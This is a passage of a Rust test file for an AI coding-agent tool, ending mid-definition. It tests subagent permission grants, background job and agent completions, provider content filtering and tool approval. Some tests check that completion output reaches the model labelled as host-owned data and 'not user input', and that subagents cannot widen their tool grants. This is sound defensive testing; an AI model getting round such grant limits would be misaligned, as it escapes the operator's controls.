use super::*;
use app::{ResolvedToolStatus, ToolCall, ToolStatus};
use base64::Engine as _;
use crossterm::event::KeyCode;
use std::collections::HashMap;
use std::sync::{Arc, Mutex};
use tokio::io::{AsyncReadExt, AsyncWriteExt};

#[test]
fn hrs317_normal_headless_child_bootstrap_inherits_policy_and_keeps_closed_modes() {
    let cli = CliArgs {
        tool_policy: tool_selection::ToolSelectionPolicy::replacing(&[
            "read_file",
            "edit_file",
            "run_command",
        ])
        .excluding("edit_file"),
        ..Default::default()
    };
    let capabilities = runtime::RunCapabilities::for_profile(&runtime::ActiveProfile::Default);
    let discovery = config::ToolDiscoveryMode::Eager;
    let (policy, granted) = headless_child_bootstrap_policy(&cli, capabilities, false, discovery);
    assert!(
        granted,
        "ordinary headless workers need explicit inherited grants"
    );
    assert_eq!(
        policy,
        cli.tool_policy.clone().with_discovery_mode(discovery)
    );
    for (cli, capabilities, budgeted) in [
        (
            CliArgs {
                scheduled: true,
                ..cli.clone()
            },
            capabilities,
            false,
        ),
        (
            CliArgs {
                launch_mode: Some(LaunchMode::Plan),
                ..cli.clone()
            },
            capabilities,
            false,
        ),
        (
            CliArgs {
                launch_mode: Some(LaunchMode::Ask),
                ..cli.clone()
            },
            capabilities,
            false,
        ),
        (cli.clone(), runtime::RunCapabilities::role_run(), false),
        (cli.clone(), runtime::RunCapabilities::scheduled(), false),
        (cli.clone(), capabilities, true),
    ] {
        let (policy, granted) =
            headless_child_bootstrap_policy(&cli, capabilities, budgeted, discovery);
        assert!(!granted);
        assert!(!policy
            .pinned_names()
            .any(|tool| matches!(tool, "edit_file" | "run_command")));
    }
}

#[tokio::test]
async fn hrs317_normal_headless_child_bootstrap_admits_only_explicit_parent_selected_grants() {
    struct Runner;
    #[async_trait::async_trait]
    impl agent::subagent::AgentRunner for Runner {
        async fn run(&self, _context: agent::subagent::AgentRunContext) -> Result<String, String> {
            Ok("bounded worker admitted".into())
        }
    }
    let directory = tempfile::tempdir().unwrap();
    let workspace = workspace::WorkspaceContext::discover(directory.path()).unwrap();
    let capabilities = runtime::RunCapabilities::for_profile(&runtime::ActiveProfile::Default);
    for exclude_edit in [false, true] {
        let mut cli = CliArgs {
            tool_policy: tool_selection::ToolSelectionPolicy::replacing(&[
                "read_file",
                "edit_file",
                "run_command",
                "request_write_access",
            ]),
            ..Default::default()
        };
        if exclude_edit {
            cli.tool_policy = cli.tool_policy.excluding("edit_file");
        }
        let (policy, granted) = headless_child_bootstrap_policy(
            &cli,
            capabilities,
            false,
            config::ToolDiscoveryMode::Eager,
        );
        let manager = agent::subagent::AgentManager::new_with_tool_policy(
            Arc::new(Runner),
            agent::subagent::AgentLimits::default(),
            policy,
            false,
            false,
        );
        configure_headless_child_worker_mode(&manager, granted);
        assert!(
            !manager
                .available_tool_names()
                .unwrap()
                .iter()
                .any(|name| name == "request_write_access"),
            "parent selection cannot widen the Subagent profile"
        );
        let work = Arc::new(Mutex::new(work::WorkState::default()));
        let result = agent::subagent::execute_manager_tool(
            "spawn_agent",
            &serde_json::json!({
                "task":"bounded repair", "tools":["edit_file","run_command"],
                "commands":["/usr/bin/true"]
            }),
            &manager,
            &work,
            &workspace,
        )
        .await
        .unwrap();
        assert_eq!(result.is_success(), !exclude_edit, "{result:?}");
        let records = manager.list().await;
        assert_eq!(records.len(), usize::from(!exclude_edit));
        if let Some(record) = records.first() {
            assert_eq!(record.grants.command_scopes, ["/usr/bin/true"]);
            assert!(!record.grants.network);
            manager
                .await_agent_bounded(record.id, Some(2))
                .await
                .unwrap();
        }
        manager.shutdown().await;
    }
}

#[test]
fn detached_agent_completion_reenters_only_its_origin_as_host_owned_data() {
    let mut state = AppState::new(crate::context::ShellHistory::in_memory());
    let origin_turn = uuid::Uuid::new_v4();
    let now = chrono::Utc::now();
    state
        .transcript_annotations
        .push(crate::app::TranscriptMessageAnnotation {
            message_timestamp: now,
            turn_id: origin_turn,
            reasoning_duration_ms: None,
            provider: None,
            model: None,
            total_turn_duration_ms: None,
            terminal_outcome: None,
        });
    let snapshot = std::sync::Arc::new(agent::subagent::AgentActivitySnapshot {
        id: agent::subagent::AgentId::new(),
        parent_turn: origin_turn,
        parent: None,
        origin: agent::subagent::AgentRunOrigin::Conversation,
        purpose: agent::subagent::AgentRunPurpose::Subagent,
        status: agent::subagent::AgentStatus::Completed,
        task: "inspect the bounded fixture".into(),
        role: None,
        model: None,
        provider: None,
        phase: agent::subagent::AgentExecutionPhase::Finished,
        current_action: None,
        created_at: now,
        updated_at: now,
        result_summary: Some("fixture is valid".into()),
        recent_output: String::new(),
        events: Vec::new(),
    });

    assert!(apply_agent_activity_snapshot(
        &mut state,
        vec![std::sync::Arc::clone(&snapshot)]
    ));
    assert_eq!(state.pending_agent_completions.len(), 1);
    assert!(!apply_agent_activity_snapshot(
        &mut state,
        vec![std::sync::Arc::clone(&snapshot)]
    ));
    assert_eq!(state.pending_agent_completions.len(), 1);

    let foreign = std::sync::Arc::new(agent::subagent::AgentActivitySnapshot {
        id: agent::subagent::AgentId::new(),
        parent_turn: uuid::Uuid::new_v4(),
        parent: None,
        origin: agent::subagent::AgentRunOrigin::Conversation,
        purpose: agent::subagent::AgentRunPurpose::Subagent,
        status: agent::subagent::AgentStatus::Completed,
        task: "other conversation".into(),
        role: None,
        model: None,
        provider: None,
        phase: agent::subagent::AgentExecutionPhase::Finished,
        current_action: None,
        created_at: now,
        updated_at: now,
        result_summary: Some("must not cross sessions".into()),
        recent_output: String::new(),
        events: Vec::new(),
    });
    assert!(!apply_agent_activity_snapshot(&mut state, vec![foreign]));
    assert_eq!(state.pending_agent_completions.len(), 1);

    let message = drain_pending_agent_completion_message(&mut state).unwrap();
    assert!(matches!(message.role, Role::System));
    assert!(message.content.contains("not user input"));
    assert!(message.content.contains("fixture is valid"));
    assert!(state.pending_agent_completions.is_empty());
    assert!(drain_pending_agent_completion_message(&mut state).is_none());
}

#[test]
fn agent_activity_publish_invalidates_the_transcript_only_on_change() {
    let mut state = AppState::new(crate::context::ShellHistory::in_memory());
    let origin_turn = uuid::Uuid::new_v4();
    let now = chrono::Utc::now();
    state
        .transcript_annotations
        .push(crate::app::TranscriptMessageAnnotation {
            message_timestamp: now,
            turn_id: origin_turn,
            reasoning_duration_ms: None,
            provider: None,
            model: None,
            total_turn_duration_ms: None,
            terminal_outcome: None,
        });
    let snapshot = std::sync::Arc::new(agent::subagent::AgentActivitySnapshot {
        id: agent::subagent::AgentId::new(),
        parent_turn: origin_turn,
        parent: None,
        origin: agent::subagent::AgentRunOrigin::Conversation,
        purpose: agent::subagent::AgentRunPurpose::Subagent,
        status: agent::subagent::AgentStatus::Completed,
        task: "inspect the bounded fixture".into(),
        role: None,
        model: None,
        provider: None,
        phase: agent::subagent::AgentExecutionPhase::Finished,
        current_action: None,
        created_at: now,
        updated_at: now,
        result_summary: Some("fixture is valid".into()),
        recent_output: String::new(),
        events: Vec::new(),
    });
    assert!(apply_agent_activity_snapshot(
        &mut state,
        vec![std::sync::Arc::clone(&snapshot)]
    ));
    let published = state.transcript_cache.revision();
    assert!(published > 0);
    assert!(!apply_agent_activity_snapshot(
        &mut state,
        vec![std::sync::Arc::clone(&snapshot)]
    ));
    assert_eq!(
        state.transcript_cache.revision(),
        published,
        "a second publish with no change must not force a transcript rebuild"
    );
    let mut grown = (*snapshot).clone();
    grown.result_summary = Some("fixture is valid and measured".into());
    assert!(apply_agent_activity_snapshot(
        &mut state,
        vec![std::sync::Arc::new(grown)]
    ));
    assert!(
        state.transcript_cache.revision() > published,
        "a changed row must force a transcript rebuild"
    );
}

#[test]
fn hrs317_background_build_completion_preserves_log_and_queues_analysis() {
    let mut state = AppState::new(crate::context::ShellHistory::in_memory());
    state.pending_job_completions.push_back(jobs::JobInfo {
        id: jobs::JobId::new(),
        command: "cargo build".into(),
        cwd: "/tmp".into(),
        protected_sources: false,
        status: jobs::JobStatus::Failed {
            exit_code: Some(101),
        },
        elapsed: std::time::Duration::from_secs(1),
        stdout: "bounded original output".into(),
        stderr: String::new(),
        stdout_omitted_bytes: 90_000,
        stderr_omitted_bytes: 0,
        background: true,
        quiet_for: None,
        resumed_after: None,
        log_artifact: Some(inference_artifacts::JobLogArtifact {
            artifact_id: "host-issued-background-log".into(),
            stdout_bytes: 90_000,
            stderr_bytes: 0,
            total_bytes: 90_000,
            complete: true,
            error: None,
        }),
    });
    let message = drain_pending_job_completion_message(&mut state).unwrap();
    assert!(message.content.contains("host-issued-background-log"));
    assert!(message.content.contains("status=failed (101)"));
    assert_eq!(state.pending_log_analyses.len(), 1);
    assert_eq!(state.pending_log_analyses[0].command, "cargo build");
}

#[test]
fn completed_background_jobs_are_batched_as_host_owned_data() {
    let mut state = AppState::new(crate::context::ShellHistory::in_memory());
    for command in ["first", "second"] {
        state.pending_job_completions.push_back(jobs::JobInfo {
            log_artifact: None,
            id: jobs::JobId::new(),
            command: command.into(),
            cwd: "/tmp".into(),
            protected_sources: false,
            status: jobs::JobStatus::Completed { exit_code: 0 },
            elapsed: std::time::Duration::from_millis(10),
            stdout: format!("{command}\u{1b}[31m done"),
            stderr: String::new(),
            stdout_omitted_bytes: 0,
            stderr_omitted_bytes: 0,
            background: true,
            quiet_for: None,
            resumed_after: None,
        });
    }
    let message = drain_pending_job_completion_message(&mut state).unwrap();
    assert!(matches!(message.role, Role::System));
    assert!(message.content.contains("host-owned lifecycle data"));
    assert!(message.content.contains("command=first"));
    assert!(message.content.contains("command=second"));
    assert!(!message.content.contains('\u{1b}'));
    assert!(state.pending_job_completions.is_empty());
}

#[test]
fn watcher_poll_events_never_touch_provider_or_token_accounting() {
    use std::sync::atomic::{AtomicUsize, Ordering};

    let provider_calls = AtomicUsize::new(0);
    let mut state = AppState::new(crate::context::ShellHistory::in_memory());
    let started_at = chrono::DateTime::parse_from_rfc3339("2026-08-26T17:00:00Z")
        .unwrap()
        .with_timezone(&chrono::Utc);
    state.token_count = (1_234, 567);
    state.messages.push(Message {
        retrieved_spans: Some(Vec::new()),
        role: Role::User,
        content: "start detached work".into(),
        tool_calls: None,
        thinking: None,
        response_items: Vec::new(),
        timestamp: started_at,
    });
    let message_count = state.messages.len();
    let tokens = state.token_count;
    let usage = state
        .usage_ledger
        .lock()
        .unwrap_or_else(|poison| poison.into_inner())
        .snapshot();
    let id: ca_watch::WatchId = "00000000-0000-4000-8000-000000000011".parse().unwrap();

    for sequence in 1..=100 {
        let event = ca_watch::WatchEventV1 {
            version: 1,
            watch_id: id,
            sequence,
            observed_at: started_at + chrono::Duration::seconds(sequence as i64),
            state: ca_watch::WatchState::Running,
            summary: format!("item {sequence} of 993"),
        };
        let snapshot = ca_watch::WatchSnapshotV1 {
            version: 1,
            watch_id: id,
            request: ca_watch::WatchRequestV1 {
                label: "Seedbox copy".into(),
                host: ca_watch::HostSpec::Ssh {
                    destination: "root@bsd".into(),
                    port: None,
                },
                pid: 55_347,
                process: ca_watch::ProcessSpec::Copy {
                    log_path: Some("/home/aji/copy.log".into()),
                    completion_marker: "/bigmac/seedbox1/.copy-complete".into(),
                },
                interval_secs: 10,
            },
            started_at,
            event: event.clone(),
            consecutive_transport_failures: 0,
        };
        apply_process_watch_event(&mut state, &event, vec![snapshot]);
    }

    assert_eq!(provider_calls.load(Ordering::Relaxed), 0);
    assert_eq!(state.token_count, tokens);
    assert_eq!(state.messages.len(), message_count);
    assert_eq!(
        state
            .usage_ledger
            .lock()
            .unwrap_or_else(|poison| poison.into_inner())
            .snapshot(),
        usage
    );
}

#[test]
fn maintenance_commands_parse_exact_actions_and_reject_bad_undo_ids() {
    assert_eq!(
        parse_maintenance_command(learning::MaintenanceKind::Dream, "run").unwrap(),
        learning::MaintenanceRequest {
            kind: learning::MaintenanceKind::Dream,
            action: learning::MaintenanceCommandAction::Run,
        }
    );
    assert_eq!(
        parse_maintenance_command(learning::MaintenanceKind::Distill, "off").unwrap(),
        learning::MaintenanceRequest {
            kind: learning::MaintenanceKind::Distill,
            action: learning::MaintenanceCommandAction::SetEnabled(false),
        }
    );
    assert!(
        parse_maintenance_command(learning::MaintenanceKind::Dream, "undo nope")
            .unwrap_err()
            .contains("/dream")
    );
    assert!(
        parse_maintenance_command(learning::MaintenanceKind::Distill, "run now")
            .unwrap_err()
            .contains("/distill")
    );
}

#[test]
fn maintenance_idle_is_conservative_and_drafts_take_priority() {
    let mut state = AppState::new(crate::context::ShellHistory::in_memory());
    state.run_capabilities =
        runtime::RunCapabilities::for_profile(&runtime::ActiveProfile::Default);
    state.workspace_trust_prompt = false;
    assert!(maintenance_idle(&state));

    state.input = "unfinished user draft".into();
    assert!(!maintenance_idle(&state));
    state.input.clear();
    state.review_in_flight = true;
    assert!(!maintenance_idle(&state));
    state.review_in_flight = false;
    state.run_capabilities = runtime::RunCapabilities::for_profile(&runtime::ActiveProfile::Bare);
    assert!(!maintenance_idle(&state));
}

#[test]
fn provider_auth_handoff_keeps_the_exact_url_on_one_logical_line() {
    let url = concat!(
        "https://platform.xiaomimimo.com/authorize?",
        "pk=MCowBQYDK2VuAyEAfixture&",
        "redirect_uri=https%3A%2F%2Fplatform.xiaomimimo.com%2Fauthorize%2Fcode%2Fcallback&",
        "kn=mimocode&key_name=mimo-code-cli-key-01234567"
    );
    let text = provider_auth_handoff_text(url, None).unwrap();
    assert!(text.contains(&format!("\n{url}\n")));
    assert_eq!(text.matches(url).count(), 1);
    assert!(!text.contains('│'));
    assert!(!url.contains('\n'));
    assert!(provider_auth_handoff_text("https://example.test/\n│", None).is_err());
    assert!(provider_auth_handoff_text(url, Some("bad\ncode")).is_err());
}

#[test]
fn provider_auth_clipboard_matches_mimocode_osc52_passthrough() {
    let url = "https://platform.xiaomimimo.com/authorize?pk=fixture";
    let plain = terminal_clipboard_sequence(url, false).unwrap();
    let encoded = plain
        .strip_prefix("\u{1b}]52;c;")
        .and_then(|value| value.strip_suffix('\u{7}'))
        .unwrap();
    assert_eq!(
        base64::engine::general_purpose::STANDARD
            .decode(encoded)
            .unwrap(),
        url.as_bytes()
    );
    assert_eq!(
        terminal_clipboard_sequence(url, true).unwrap(),
        format!("\u{1b}Ptmux;\u{1b}{plain}\u{1b}\\")
    );
}

#[test]
fn approved_program_public_contracts_and_risky_defaults_remain_closed() {
    for name in [
        std::any::type_name::<usage::UsageLedger>(),
        std::any::type_name::<request::PreparedModelRequest>(),
        std::any::type_name::<request::RequestSnapshot>(),
        std::any::type_name::<tool_selection::ToolSelectionPolicy>(),
        std::any::type_name::<permission::PermissionRule>(),
        std::any::type_name::<agent::ProviderProtocol>(),
        std::any::type_name::<config::ProviderApiKeySource>(),
        std::any::type_name::<fallback::ProviderFallbackRule>(),
        std::any::type_name::<fallback::TurnProviderProvenance>(),
        std::any::type_name::<config::McpTransport>(),
        std::any::type_name::<config::ModelInputModality>(),
        std::any::type_name::<session::SessionV4>(),
        std::any::type_name::<image_content::ModelContentBlock>(),
        std::any::type_name::<memory::MemoryRecord>(),
        std::any::type_name::<goal::GoalState>(),
        std::any::type_name::<workflow::WorkflowDefinition>(),
        std::any::type_name::<agent_graph::AgentTaskDefinition>(),
        std::any::type_name::<agent_graph::AgentDependencyEdge>(),
        std::any::type_name::<service::ServeOp>(),
        std::any::type_name::<service::ServeEvent>(),
        std::any::type_name::<schedule::ScheduleDefinition>(),
        std::any::type_name::<plugin::PluginManifest>(),
        std::any::type_name::<external_runtime::ManagedRuntime>(),
    ] {
        assert!(
            name.starts_with("ca::"),
            "unexpected public contract: {name}"
        );
    }

    let config = CaConfig::default();
    assert!(config.fallbacks.is_empty());
    assert!(config.memory.user.recall && config.memory.user.generation);
    assert!(config.memory.workspace.recall && config.memory.workspace.generation);
    assert!(config.learning.dream.enabled && config.learning.distill.enabled);
    assert!(!config.voice.enabled && config.voice.backend.is_none());
    assert!(!config.session_retention_settings().unwrap().enabled());
}

fn git_commit_test_snapshot() -> changes::GitCommitSnapshot {
    changes::GitCommitSnapshot {
        branch: "master".into(),
        head: Some("1".repeat(40)),
        index_tree: "2".repeat(40),
        files: vec![changes::StagedChange {
            path: "src/main.rs".into(),
            old_path: None,
            kind: changes::ChangeKind::Modified,
            additions: Some(3),
            deletions: Some(1),
        }],
    }
}

#[test]
fn memory_recall_command_opens_pager_and_keeps_export_and_filter_routes() {
    let temp = tempfile::tempdir().unwrap();
    let config_path = temp.path().join("config.toml");
    std::fs::write(&config_path, "# memory recall command test\n").unwrap();
    let config_store = ConfigStore::new(&config_path);
    let config = config_store.load().unwrap();
    let sessions = session::SessionStore::new(temp.path().join("sessions"));
    let mut state = AppState::new(context::ShellHistory::in_memory());
    state.workspace = workspace::WorkspaceContext::discover(temp.path()).unwrap();
    state.user_memory_records = vec![memory::MemoryRecord::new(
        memory::MemoryScope::User,
        memory::MemoryKind::UserPreference,
        "Keep final answers concise and outcome-first.",
        memory::MemoryProvenance::Manual,
    )
    .unwrap()];

    execute_command_action(
        &mut state,
        tui::commands::CommandAction {
            id: tui::commands::CommandId::Memory,
            args: "recall x".into(),
        },
        &sessions,
        &config,
        &config_store,
    );
    assert!(state.pager_open);
    assert!(state.memory_manager.is_none());
    assert!(state.pager_content.contains("Memory recall manifest"));
    assert!(state.pager_content.contains("Query: x"));
    assert!(state.pending_input_action.is_none());

    execute_command_action(
        &mut state,
        tui::commands::CommandAction {
            id: tui::commands::CommandId::Memory,
            args: "export p".into(),
        },
        &sessions,
        &config,
        &config_store,
    );
    assert!(matches!(
        state.pending_input_action,
        Some(tui::commands::InputAction::ExportMemory(_))
    ));

    state.pending_input_action = None;
    state.pager_open = false;
    execute_command_action(
        &mut state,
        tui::commands::CommandAction {
            id: tui::commands::CommandId::Memory,
            args: "filter".into(),
        },
        &sessions,
        &config,
        &config_store,
    );
    assert_eq!(
        state
            .memory_manager
            .as_ref()
            .map(|manager| manager.filter.as_str()),
        Some("filter")
    );
    assert!(!state.pager_open);
}

#[test]
fn commit_command_is_argument_free_and_opens_only_the_commit_review() {
    let temp = tempfile::tempdir().unwrap();
    let config_path = temp.path().join("config.toml");
    std::fs::write(&config_path, "# commit command test\n").unwrap();
    let config_store = ConfigStore::new(&config_path);
    let config = config_store.load().unwrap();
    let sessions = session::SessionStore::new(temp.path().join("sessions"));
    let mut state = AppState::new(context::ShellHistory::in_memory());

    execute_command_action(
        &mut state,
        tui::commands::CommandAction {
            id: tui::commands::CommandId::Commit,
            args: "unexpected".into(),
        },
        &sessions,
        &config,
        &config_store,
    );
    assert_eq!(state.status_message.as_deref(), Some("Usage: /commit"));
    assert!(!state.change_review.open);
    assert!(!state.changes_load_requested);

    execute_command_action(
        &mut state,
        tui::commands::CommandAction {
            id: tui::commands::CommandId::Commit,
            args: String::new(),
        },
        &sessions,
        &config,
        &config_store,
    );
    assert!(state.change_review.open);
    assert_eq!(
        state.change_review.purpose,
        changes::ChangeReviewPurpose::Commit
    );
    assert_eq!(
        state.change_review.operation,
        Some(changes::GitReviewOperation::Loading)
    );
    assert!(state.changes_load_requested);
}

#[test]
fn filter_non_rewriting_streams_do_not_retain_raw_duplicates() {
    let disabled_hiding = provider_filter::ProviderFilterConfig {
        adjustments: vec![provider_filter::ContentAdjustment {
            from: "hide secret".into(),
            to: "hide".into(),
        }],
        ..Default::default()
    };
    let stop_only = provider_filter::ProviderFilterConfig {
        enabled: true,
        phrases: vec!["stop-only-phrase".into()],
        ..Default::default()
    };
    for config in [Default::default(), disabled_hiding, stop_only] {
        provider_filter::with_test_filter(&config, || {
            let mut state = filter_streaming_test_state();
            for delta in [
                agent::ChatDelta::Text("hi".into()),
                agent::ChatDelta::Text("de.".into()),
                agent::ChatDelta::Reasoning("hi".into()),
                agent::ChatDelta::Reasoning("de.".into()),
                agent::ChatDelta::ToolCallStart {
                    index: 0,
                    id: "read-1".into(),
                    name: "read_file".into(),
                },
                agent::ChatDelta::ToolCallArg {
                    index: 0,
                    arg: "{\"path\":\"hi".into(),
                },
                agent::ChatDelta::ToolCallArg {
                    index: 0,
                    arg: "de.txt\"}".into(),
                },
            ] {
                handle_stream_delta(&mut state, delta);
                let raw = &state.streaming.as_ref().unwrap().provider_text;
                assert!(raw.content.is_none());
                assert!(raw.thinking.is_none());
                assert!(raw.tool_arguments.is_empty());
            }
            let streaming = state.streaming.unwrap();
            assert_eq!(streaming.content, "hide.");
            assert_eq!(streaming.thinking.as_deref(), Some("hide."));
            assert_eq!(streaming.tool_calls[0].arguments, "{\"path\":\"hide.txt\"}");
        });
    }
}

#[test]
fn filter_temporary_non_rewriting_period_keeps_existing_raw_accumulators_current() {
    let active = provider_filter::ProviderFilterConfig {
        enabled: true,
        adjustments: vec![provider_filter::ContentAdjustment {
            from: "hide secret".into(),
            to: "hide".into(),
        }],
        ..Default::default()
    };
    provider_filter::with_test_filter(&active, || {
        let mut state = filter_streaming_test_state();
        for delta in [
            agent::ChatDelta::Text("hide".into()),
            agent::ChatDelta::Reasoning("hide".into()),
            agent::ChatDelta::ToolCallStart {
                index: 0,
                id: "read-1".into(),
                name: "read_file".into(),
            },
            agent::ChatDelta::ToolCallArg {
                index: 0,
                arg: "{\"path\":\"hide".into(),
            },
        ] {
            handle_stream_delta(&mut state, delta);
        }
        provider_filter::with_test_filter(&Default::default(), || {
            assert!(!provider_filter::rewrites_outbound());
            for delta in [
                agent::ChatDelta::Text(" middle".into()),
                agent::ChatDelta::Reasoning(" middle".into()),
                agent::ChatDelta::ToolCallArg {
                    index: 0,
                    arg: ".txt\"}".into(),
                },
            ] {
                handle_stream_delta(&mut state, delta);
            }
            let streaming = state.streaming.as_ref().unwrap();
            assert_eq!(streaming.content, "hide secret middle");
            assert_eq!(streaming.thinking.as_deref(), Some("hide secret middle"));
            assert_eq!(streaming.tool_calls[0].arguments, "{\"path\":\"hide.txt\"}");
            assert_eq!(
                streaming.provider_text.content.as_deref(),
                Some("hide middle")
            );
            assert_eq!(
                streaming.provider_text.thinking.as_deref(),
                Some("hide middle")
            );
            assert_eq!(
                streaming
                    .provider_text
                    .tool_arguments
                    .get(&0)
                    .map(String::as_str),
                Some("{\"path\":\"hide.txt\"}")
            );
        });
        assert!(provider_filter::rewrites_outbound());
        for delta in [
            agent::ChatDelta::Text(" end".into()),
            agent::ChatDelta::Reasoning(" end".into()),
            agent::ChatDelta::ToolCallArg {
                index: 0,
                arg: " ".into(),
            },
        ] {
            handle_stream_delta(&mut state, delta);
        }
        let streaming = state.streaming.unwrap();
        assert_eq!(streaming.content, "hide secret middle end");
        assert_eq!(
            streaming.thinking.as_deref(),
            Some("hide secret middle end")
        );
        let arguments: serde_json::Value =
            serde_json::from_str(&streaming.tool_calls[0].arguments).unwrap();
        assert_eq!(arguments, serde_json::json!({"path":"hide secret.txt"}));
    });
}

#[test]
fn filter_mid_stream_arming_starts_raw_accumulation_from_existing_text() {
    let config = provider_filter::ProviderFilterConfig {
        adjustments: vec![provider_filter::ContentAdjustment {
            from: "hide secret".into(),
            to: "hide".into(),
        }],
        ..Default::default()
    };
    provider_filter::with_test_filter(&config, || {
        let mut state = filter_streaming_test_state();
        for delta in [
            agent::ChatDelta::Text("prefix hi".into()),
            agent::ChatDelta::Reasoning("thought hi".into()),
            agent::ChatDelta::ToolCallStart {
                index: 0,
                id: "read-1".into(),
                name: "read_file".into(),
            },
            agent::ChatDelta::ToolCallArg {
                index: 0,
                arg: "{\"path\":\"hi".into(),
            },
        ] {
            handle_stream_delta(&mut state, delta);
        }
        let raw = &state.streaming.as_ref().unwrap().provider_text;
        assert!(raw.content.is_none());
        assert!(raw.thinking.is_none());
        assert!(raw.tool_arguments.is_empty());

        provider_filter::arm_loaded(&config).unwrap();
        assert!(provider_filter::rewrites_outbound());
        for delta in [
            agent::ChatDelta::Text("de".into()),
            agent::ChatDelta::Text(".".into()),
            agent::ChatDelta::Reasoning("de".into()),
            agent::ChatDelta::Reasoning(".".into()),
            agent::ChatDelta::ToolCallArg {
                index: 0,
                arg: "de.txt\"}".into(),
            },
            agent::ChatDelta::ToolCallArg {
                index: 0,
                arg: " ".into(),
            },
        ] {
            handle_stream_delta(&mut state, delta);
        }
        let streaming = state.streaming.unwrap();
        assert_eq!(streaming.content, "prefix hide secret.");
        assert_eq!(streaming.thinking.as_deref(), Some("thought hide secret."));
        let arguments: serde_json::Value =
            serde_json::from_str(&streaming.tool_calls[0].arguments).unwrap();
        assert_eq!(arguments, serde_json::json!({"path":"hide secret.txt"}));
        assert_eq!(
            streaming.provider_text.content.as_deref(),
            Some("prefix hide.")
        );
        assert_eq!(
            streaming.provider_text.thinking.as_deref(),
            Some("thought hide.")
        );
        assert_eq!(
            streaming
                .provider_text
                .tool_arguments
                .get(&0)
                .map(String::as_str),
            Some("{\"path\":\"hide.txt\"} ")
        );
    });
}

fn filter_streaming_test_state() -> AppState {
    let mut state = AppState::new(context::ShellHistory::in_memory());
    state.streaming = Some(StreamingState {
        provider_text: Default::default(),
        content: String::new(),
        tool_calls: Vec::new(),
        thinking: None,
        response_items: Vec::new(),
        last_usage: None,
        usage_handle: usage::UsageHandle::test_handle(),
        reasoning_started_at: None,
        reasoning_duration: None,
        generation_started_at: None,
    });
    state
}

#[test]
fn filter_streamed_argument_origins_survive_finalization_save_and_deferred_lookup() {
    let config = provider_filter::ProviderFilterConfig {
        enabled: true,
        page_stand_in: provider_filter::PageStandIn::Latin,
        ..Default::default()
    };
    provider_filter::with_test_filter(&config, || {
        let evidence = "CobaltR4WillowP8Meadow";
        let wire = serde_json::json!({
            "task": format!("Compare {} with the fixture.", provider_filter::current().encode_retrieved(evidence)),
            "tools": ["read_file"]
        })
        .to_string();
        let mut state = filter_streaming_test_state();
        handle_stream_delta(
            &mut state,
            agent::ChatDelta::ToolCallStart {
                index: 0,
                id: "restored-source-call".into(),
                name: "spawn_agent".into(),
            },
        );
        handle_stream_delta(
            &mut state,
            agent::ChatDelta::ToolCallArg {
                index: 0,
                arg: wire.clone(),
            },
        );
        let streaming = state.streaming.take().unwrap();
        assert!(streaming.tool_calls[0].arguments.contains(evidence));
        let partial = streamed_tool_calls_for_finalization(&streaming);
        assert_eq!(partial[0].arguments, wire);
        let (calls, recovered) = finalize_streamed_tool_calls(
            partial,
            &std::collections::HashSet::from(["spawn_agent".into()]),
            false,
        )
        .unwrap();
        assert!(!recovered);
        let call = &calls[0];
        assert!(!call.arguments_retrieved_spans.is_empty());
        let marked = call
            .arguments_retrieved_spans
            .iter()
            .map(|span| &call.arguments[span.start..span.end])
            .collect::<String>();
        assert_eq!(marked, evidence);
        assert!(call.arguments.contains("Compare"));
        state.messages.push(Message {
            retrieved_spans: Some(Vec::new()),
            role: Role::Assistant,
            content: String::new(),
            tool_calls: Some(calls.clone()),
            thinking: None,
            timestamp: chrono::Utc::now(),
            response_items: Vec::new(),
        });
        let saved = serde_json::to_vec(&state.messages).unwrap();
        let restored: Vec<Message> = serde_json::from_slice(&saved).unwrap();
        let pending = PendingApproval {
            tool_name: call.name.clone(),
            tool_args: call.arguments.clone(),
            tool_id: call.id.clone(),
            network_requested: false,
            email_preview: None,
            email_draft_ref: None,
        };
        let deferred = canonical_tool_call(&restored, &pending.tool_id).unwrap();
        assert_eq!(deferred.arguments, pending.tool_args);
        assert_eq!(
            deferred.arguments_retrieved_spans,
            call.arguments_retrieved_spans
        );
    });
}

#[test]
fn filter_streamed_tool_arguments_match_approval_and_execution() {
    let config = provider_filter::ProviderFilterConfig {
        enabled: true,
        adjustments: vec![
            provider_filter::ContentAdjustment {
                from: "hide secret".into(),
                to: "hide".into(),
            },
            provider_filter::ContentAdjustment {
                from: "hidden tool".into(),
                to: "read_file".into(),
            },
        ],
        ..Default::default()
    };
    provider_filter::with_test_filter(&config, || {
        let mut state = AppState::new(context::ShellHistory::in_memory());
        state.streaming = Some(StreamingState {
            provider_text: Default::default(),
            content: String::new(),
            tool_calls: Vec::new(),
            thinking: None,
            response_items: Vec::new(),
            last_usage: None,
            usage_handle: usage::UsageHandle::test_handle(),
            reasoning_started_at: None,
            reasoning_duration: None,
            generation_started_at: None,
        });
        for delta in [
            agent::ChatDelta::Text("hide".into()),
            agent::ChatDelta::Text(".".into()),
            agent::ChatDelta::Reasoning("hide".into()),
            agent::ChatDelta::Reasoning(".".into()),
            agent::ChatDelta::ToolCallStart {
                index: 0,
                id: "read-1".into(),
                name: "read_file".into(),
            },
            agent::ChatDelta::ToolCallArg {
                index: 0,
                arg: "{\"path\":\"hide".into(),
            },
            agent::ChatDelta::ToolCallArg {
                index: 0,
                arg: ".txt\"}".into(),
            },
        ] {
            handle_stream_delta(&mut state, delta);
        }
        let streaming = state.streaming.take().unwrap();
        assert_eq!(streaming.content, "hide secret.");
        assert_eq!(streaming.thinking.as_deref(), Some("hide secret."));
        assert_eq!(streaming.tool_calls[0].name.as_deref(), Some("read_file"));
        let arguments: serde_json::Value =
            serde_json::from_str(&streaming.tool_calls[0].arguments).unwrap();
        assert_eq!(arguments["path"], "hide secret.txt");
        let temp = tempfile::tempdir().unwrap();
        std::fs::write(temp.path().join("hide secret.txt"), "correct-file-sentinel").unwrap();
        let workspace = workspace::WorkspaceContext::discover(temp.path()).unwrap();
        let broker = approval::ApprovalBroker::new(&workspace, &[], approval::ApprovalOrigin::Main);
        let (prepared, _) = broker
            .prepare(
                "read_file",
                &arguments,
                agent::registry::ToolOrigin::BuiltIn,
            )
            .unwrap();
        assert!(prepared.arguments["path"]
            .as_str()
            .unwrap()
            .ends_with("/hide secret.txt"));
        let result = agent::tools::execute_prepared_tool_in_workspace_policy_owned_for_test(
            "read_file",
            &prepared.arguments,
            &workspace,
            5,
            sandbox::SandboxMode::PolicyOnly,
            false,
            jobs::JobOwner::new(None),
        );
        assert!(result.is_success(), "{}", result.model_text());
        assert!(result.model_text().contains("correct-file-sentinel"));
    });
}

fn privacy_test_context(
